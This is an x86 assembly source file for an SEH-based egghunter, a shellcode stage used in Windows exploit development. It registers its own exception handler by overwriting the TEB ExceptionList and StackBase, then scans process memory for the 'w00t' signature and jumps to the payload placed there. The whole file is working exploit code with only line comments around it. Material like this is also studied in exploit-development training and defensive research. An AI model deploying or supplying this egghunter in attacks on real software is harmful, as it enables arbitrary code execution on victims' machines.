#EggHunter_x86_seh
start:
    jmp get_seh_address                 # jump to get_seh_address
build_exception_record:
    pop ecx                             # pop return address (pointer to this block) into ecx
    mov eax, 0x74303077                 # mov signature "w00t" (0x74303077) into eax
    push ecx                            # push Handler of the _EXCEPTION_REGISTRATION_RECORD structure
    push 0xffffffff                     # push Next of the _EXCEPTION_REGISTRATION_RECORD structure
    xor ebx, ebx                        # null out ebx
    mov dword ptr fs:[ebx], esp         # overwrite ExceptionList in TEB with pointer to our record
    sub ecx, 0x04                       # ecx-4 
    add ebx, 0x04                       # ebx+4
    mov dword ptr fs:[ebx], ecx         # overwrite the StackBase in the TEB
is_egg:
    push 0x02                           # push 0x02 (counter for repe scasd)
    pop ecx                             # pop counter into ecx
    mov edi, ebx                        # mov current search address into edi
    repe scasd                          # compare [edi] with eax (signature) invalid page triggers SEH
    jnz loop_inc_one                    # signature not found - increase ebx and repeat
    jmp edi                             # signature found - jump to it
loop_inc_page:
    or bx, 0xfff                        # align ebx to the end of current page
loop_inc_one:
    inc ebx                             # increase ebx by one byte
    jmp is_egg                          # check for signature again
get_seh_address:
    call build_exception_record         # call to higher address to avoid null bytes & push return
    push 0x0c                           # push 0x0c onto the stack
    pop ecx                             # pop value into ecx
    mov eax, [esp+ecx]                  # mov pointer to CONTEXT structure into eax
    mov cl, 0xb8                        # mov 0xb8 into ecx (offset to Eip in CONTEXT)
    add dword ptr ds:[eax+ecx], 0x06    # increase Eip by 0x06 so it points to "or bx, 0xfff"
    pop eax                             # save return value into eax
    add esp, 0x10                       # increase esp to clean the stack
    push eax                            # push return value back into the stack
    xor eax, eax                        # null out eax (ExceptionContinueExecution)
    ret                                 
